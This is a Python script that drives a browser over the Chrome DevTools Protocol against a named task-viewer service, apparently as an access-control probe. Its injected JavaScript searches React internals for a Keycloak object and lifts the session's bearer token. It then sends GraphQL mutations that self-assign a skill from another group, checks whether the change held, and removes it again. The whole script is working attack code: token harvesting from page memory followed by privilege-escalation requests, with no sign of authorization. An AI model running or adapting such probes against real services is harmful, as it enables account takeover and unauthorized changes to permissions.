"""Cross-group self-assign probe via CDP automation tab (GraphQL only):
bulk assign 26420 (group 276) to self -> read; single ASSIGN 26420 -> read;
cleanup via bulk remove if it stuck; final read."""
import json, urllib.request, sys
sys.stdout.reconfigure(encoding='utf-8')
import websocket

targets = json.loads(urllib.request.urlopen('http://127.0.0.1:9222/json/list', timeout=10).read())
pages = [t for t in targets if t.get('type') == 'page' and 'starshot.scilliance.com' in (t.get('url') or '')]
assert pages, 'no starshot page on CDP'
ws = websocket.create_connection(pages[0]['webSocketDebuggerUrl'], timeout=15)
ws.settimeout(90)

EXPR = r"""
(async () => {
  let kcObj = null;
  const seen = new Set();
  function scan(v, d) {
    if (!v || d > 7 || seen.has(v)) return;
    if (typeof v !== 'object') return;
    seen.add(v);
    try { if (typeof v.updateToken === 'function' && typeof v.token === 'string') kcObj = v; } catch(e){}
    let ks; try { ks = Object.keys(v); } catch(e){ return; }
    for (const k of ks.slice(0, 40)) {
      if (k === 'return' || k === '_owner' || k === 'child' || k === 'sibling') continue;
      try { scan(v[k], d + 1); } catch(e){}
      if (kcObj) return;
    }
  }
  const els = document.querySelectorAll('*');
  let roots = []; let cnt = 0;
  for (const el of els) { if (cnt++ > 300) break; for (const k of Object.keys(el)) { if (k.includes('__reactContainer') || k.includes('__reactFiber')) roots.push(el[k]); } if (roots.length > 5) break; }
  let nodes = 0; const stack = roots.slice();
  while (stack.length && nodes < 6000 && !kcObj) {
    const f = stack.pop(); if (!f) continue; nodes++;
    try { scan(f.memoizedState, 0); scan(f.pendingProps, 0); scan(f.memoizedProps, 0); } catch(e){}
    try { if (f.child) stack.push(f.child); if (f.sibling) stack.push(f.sibling); if (f.current) stack.push(f.current); } catch(e){}
  }
  if (!kcObj) return 'KC NOT FOUND';
  try { await kcObj.updateToken(30); } catch(e) { return 'KC REFRESH FAIL: ' + e; }
  const tok = kcObj.token;
  const GQL = 'https://task-viewer-service.scilliance.com/v0/graphql';
  const SELF = '94030ba3-68a1-49a1-93ab-05258dee03c5';
  async function gql(op, q, v) {
    const resp = await fetch(GQL, {method:'POST', headers:{'Content-Type':'application/json','Authorization':'Bearer '+tok}, body:JSON.stringify({operationName:op,query:q,variables:v||{}})});
    const t = await resp.text();
    return resp.status + ' : ' + t.slice(0, 900);
  }
  const out = [];
  async function readSelf(label) {
    out.push(label + ': ' + await gql('GetAnnotatorAccount', 'query GetAnnotatorAccount($userId: String, $page: Int, $perPage: Int) { aamAnnotators(filter: {vendorId: [], skillId: [], status: "", nameContains: "", userId: $userId, sortBy: "", orderBy: "", full: true}, page: $page, perPage: $perPage) { accounts { skills { skillId skillName value certification } } } }', {userId: SELF, page: 0, perPage: 1}));
  }
  async function bulk(updates, removals, label) {
    const q = 'mutation bulkSkillUpdate { aamUsersSkillBatchUpdate(body: {reason: "cross-group-probe", users: ["' + SELF + '"], skillRemovals: ' + JSON.stringify(removals) + ', skillUpdates: ' + JSON.stringify(updates) + '}) { modifiedUsers errors { error userRef } } }';
    out.push(label + ': ' + await gql('bulkSkillUpdate', q));
  }
  await readSelf('SELF BEFORE');
  await bulk(['26420'], [], 'BULK ASSIGN 26420 (group276) to SELF');
  await readSelf('SELF AFTER BULK');
  const q1 = 'mutation SkillUpdate($providerId: String, $userId: String, $body: UserSkillUpdateInput!) { aamUserSkillUpdate(providerId: $providerId, userId: $userId, body: $body) { modifiedUsers error { title detail status } } }';
  out.push('SINGLE ASSIGN 26420 to SELF: ' + await gql('SkillUpdate', q1, {providerId: 'idmsac', userId: SELF, body: {skillId: '26420', mode: 'ASSIGN', value: 0, certification: 'NONE', reason: 'cross-group-probe'}}));
  await readSelf('SELF AFTER SINGLE');
  await bulk([], ['26420'], 'BULK REMOVE 26420 cleanup');
  await readSelf('SELF FINAL');
  return out.join('\n');
})()
"""

ws.send(json.dumps({'id': 1, 'method': 'Runtime.evaluate', 'params': {
    'expression': EXPR, 'awaitPromise': True, 'returnByValue': True}}))
r = json.loads(ws.recv())
ws.close()
res = r.get('result') or {}
if res.get('exceptionDetails'):
    print('EXCEPTION:', json.dumps(res['exceptionDetails'])[:600])
print(((res.get('result') or {}).get('value')) or '')
